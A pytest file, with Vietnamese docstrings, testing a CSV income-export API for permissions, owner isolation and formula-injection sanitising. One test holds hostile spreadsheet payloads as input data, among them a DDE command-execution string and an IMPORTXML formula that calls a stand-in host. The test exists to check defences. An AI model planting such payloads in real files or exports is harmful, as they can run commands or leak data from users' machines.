"""Kiểm thử endpoint xuất CSV thu nhập: GET /api/v1/finance/incomes/export."""

from typing import Any

import pytest

from app.core.tests.base.base_api_test_case import BaseApiTestCase
from app.finance.models.income import Income
from app.finance.tests.helpers.finance_test_helper import currency
from app.system.tests.factories.user_factory import UserFactory
from app.system.tests.helpers.permission_helper import grant

pytestmark = pytest.mark.django_db
URL = "/api/v1/finance/incomes/export"
READ_AND_CREATE = ("finance.income.read", "finance.income.create")


class TestIncomeExportApi(BaseApiTestCase):
    """Kiểm thử phân quyền, cách ly owner và trung hòa CSV Formula Injection."""

    @pytest.mark.parametrize(
        "filters", [{"platform": "invalid-uuid"}, {"year": "invalid-year"}, {"tax_withheld": "invalid-bool"}]
    )
    def test_invalid_filters_return_400_instead_of_exporting_unfiltered_data(
        self, user: Any, login: Any, filters: dict[str, str]
    ) -> None:
        """Bộ lọc hỏng phải trả lỗi như endpoint danh sách, không âm thầm xuất toàn bộ dữ liệu."""
        grant(user, *READ_AND_CREATE)
        self.assert_error(login(user).get(URL, filters), 400, "VALIDATION_ERROR")

    def test_unauthenticated_returns_401(self, client: Any) -> None:
        """Chưa đăng nhập trả về 401."""
        assert client.get(URL).status_code == 401

    def test_forbidden_without_read_permission(self, user: Any, login: Any) -> None:
        """Thiếu quyền đọc thu nhập trả về 403."""
        assert login(user).get(URL).status_code == 403

    def test_export_keeps_accent_insensitive_search_from_the_table(self, user: Any, login: Any) -> None:
        """CSV phải giữ search của bảng, không xuất thêm các khoản khác cùng owner."""
        grant(user, *READ_AND_CREATE)
        api = login(user)
        for content in ("Nguyễn gửi tiền", "Không khớp từ khóa"):
            self.assert_success(
                api.post(
                    "/api/v1/finance/incomes",
                    {
                        "currency_id": str(currency("VND").pk),
                        "received_at": "2026-12-15T10:00:00+07:00",
                        "original_amount": "100000",
                        "content": content,
                    },
                    format="json",
                ),
                201,
            )
        response = api.get(URL, {"search": "nguyen"})
        assert response.status_code == 200
        csv_text = response.content.decode("utf-8-sig")
        assert "Nguyễn gửi tiền" in csv_text
        assert "Không khớp từ khóa" not in csv_text

    def test_export_csv_sanitizes_formula_injection_and_scopes_owner(self, login: Any) -> None:
        """Xuất CSV chỉ gồm dữ liệu của owner và gắn dấu nháy đơn trước công thức độc hại."""
        owner = UserFactory()
        other = UserFactory()
        grant(owner, *READ_AND_CREATE)
        grant(other, *READ_AND_CREATE)
        vnd = str(currency("VND").pk)

        create_res = login(owner).post(
            "/api/v1/finance/incomes",
            {
                "currency_id": vnd,
                "received_at": "2026-12-15T10:00:00+07:00",
                "original_amount": "100000",
                "content": "=cmd|'/C calc'!A0",
                "note": '@IMPORTXML("http://evil.test")',
            },
            format="json",
        )
        income_data = self.assert_success(create_res, 201)
        Income.objects.filter(pk=income_data["id"]).update(reference_code="+SUM(1,2)")

        other_res = login(other).post(
            "/api/v1/finance/incomes",
            {
                "currency_id": vnd,
                "received_at": "2026-12-15T11:00:00+07:00",
                "original_amount": "200000",
                "content": "OTHER_USER_SECRET",
            },
            format="json",
        )
        self.assert_success(other_res, 201)

        res = login(owner).get(URL)
        assert res.status_code == 200
        assert res["Content-Disposition"].startswith("attachment;")
        assert res["Cache-Control"] == "private, no-store"
        assert res["X-Content-Type-Options"] == "nosniff"
        csv_text = res.content.decode("utf-8-sig")

        assert "'=cmd|'/C calc'!A0" in csv_text
        assert "'+SUM(1,2)" in csv_text
        assert "'@IMPORTXML" in csv_text
        assert "OTHER_USER_SECRET" not in csv_text
